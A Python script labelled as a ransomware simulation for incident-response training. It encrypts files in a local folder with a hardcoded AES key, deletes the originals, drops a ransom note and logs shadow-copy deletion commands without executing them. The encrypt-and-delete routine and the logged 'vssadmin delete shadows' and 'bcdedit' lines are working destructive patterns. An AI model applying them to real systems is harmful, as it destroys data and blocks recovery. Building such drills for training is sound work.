import os
import base64
import time
import datetime
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import padding
import hashlib

# =============================================
# RANSOMWARE SIMULATION - EDUCATIONAL ONLY
# Internee.pk Incident Response Training
# =============================================

RANSOM_KEY = hashlib.sha256(b"SIMULATED_RANSOM_KEY_2025").digest()
IV = b"1234567890123456"
LOG_FILE = "../logs/incident_log.txt"

def log_event(event):
    timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log_entry = f"[{timestamp}] {event}"
    print(log_entry)
    with open(LOG_FILE, 'a') as f:
        f.write(log_entry + "\n")

def encrypt_file(filepath):
    """Simulate file encryption by ransomware"""
    with open(filepath, 'rb') as f:
        data = f.read()
    
    padder = padding.PKCS7(128).padder()
    padded = padder.update(data) + padder.finalize()
    
    cipher = Cipher(
        algorithms.AES(RANSOM_KEY),
        modes.CBC(IV),
        backend=default_backend()
    )
    enc = cipher.encryptor()
    encrypted = enc.update(padded) + enc.finalize()
    
    # .locked extension add karo
    new_path = filepath + ".locked"
    with open(new_path, 'wb') as f:
        f.write(base64.b64encode(encrypted))
    
    os.remove(filepath)
    return new_path

def drop_ransom_note(directory):
    """Ransom note drop karo"""
    note = """
!!!  YOUR FILES HAVE BEEN ENCRYPTED  !!!
================================================
[SIMULATION - EDUCATIONAL PURPOSE ONLY]

All your files have been encrypted with 
military-grade AES-256 encryption.

To recover your files:
1. Do NOT restart your computer
2. Do NOT delete encrypted files
3. Contact: ransom@fake-attacker.com
4. Bitcoin Address: 1FakeBTC...

You have 72 hours before files are deleted.

================================================
THIS IS A SIMULATION FOR INTERNEE.PK TRAINING
================================================
"""
    with open(os.path.join(directory, "README_DECRYPT.txt"), 'w') as f:
        f.write(note)

print("=" * 55)
print("  RANSOMWARE ATTACK SIMULATION")
print("  Internee.pk Incident Response Training")
print("=" * 55)

log_event("=== SIMULATION START ===")
log_event("MITRE ATT&CK: T1566 - Phishing email opened by user")
log_event("MITRE ATT&CK: T1059 - Malicious script executed")
log_event("MITRE ATT&CK: T1490 - Shadow copies deletion attempted")

print("\n[PHASE 1] Initial Access - Phishing email executed")
time.sleep(1)
log_event("PHASE 1: Attacker gained initial access via phishing")

print("[PHASE 2] Scanning for files to encrypt...")
victim_dir = "victim_files"
files = [f for f in os.listdir(victim_dir) 
         if os.path.isfile(os.path.join(victim_dir, f))]

print(f"[+] Found {len(files)} files to encrypt")
log_event(f"PHASE 2: {len(files)} files discovered for encryption")
time.sleep(1)

print("\n[PHASE 3] Encrypting files...")
log_event("PHASE 3: File encryption started - T1486")
encrypted_files = []

for filename in files:
    filepath = os.path.join(victim_dir, filename)
    new_path = encrypt_file(filepath)
    encrypted_files.append(new_path)
    print(f"  [ENCRYPTED] {filename} → {filename}.locked")
    log_event(f"ENCRYPTED: {filename} → {filename}.locked")
    time.sleep(0.5)

print("\n[PHASE 4] Dropping ransom note...")
drop_ransom_note(victim_dir)
log_event("PHASE 4: Ransom note dropped - README_DECRYPT.txt")

print("\n[PHASE 5] Attempting to disable recovery...")
log_event("PHASE 5: T1490 - Recovery inhibition simulated")
log_event("SIMULATED: vssadmin delete shadows /all /quiet")
log_event("SIMULATED: bcdedit /set recoveryenabled No")

print("\n" + "=" * 55)
print("  SIMULATION COMPLETE")
print(f"  Files Encrypted: {len(encrypted_files)}")
print("  Ransom Note: README_DECRYPT.txt")
print("  Log File: ../logs/incident_log.txt")
print("=" * 55)
print("\n[!] NOW RUN: python3 ../recovery_sim.py")

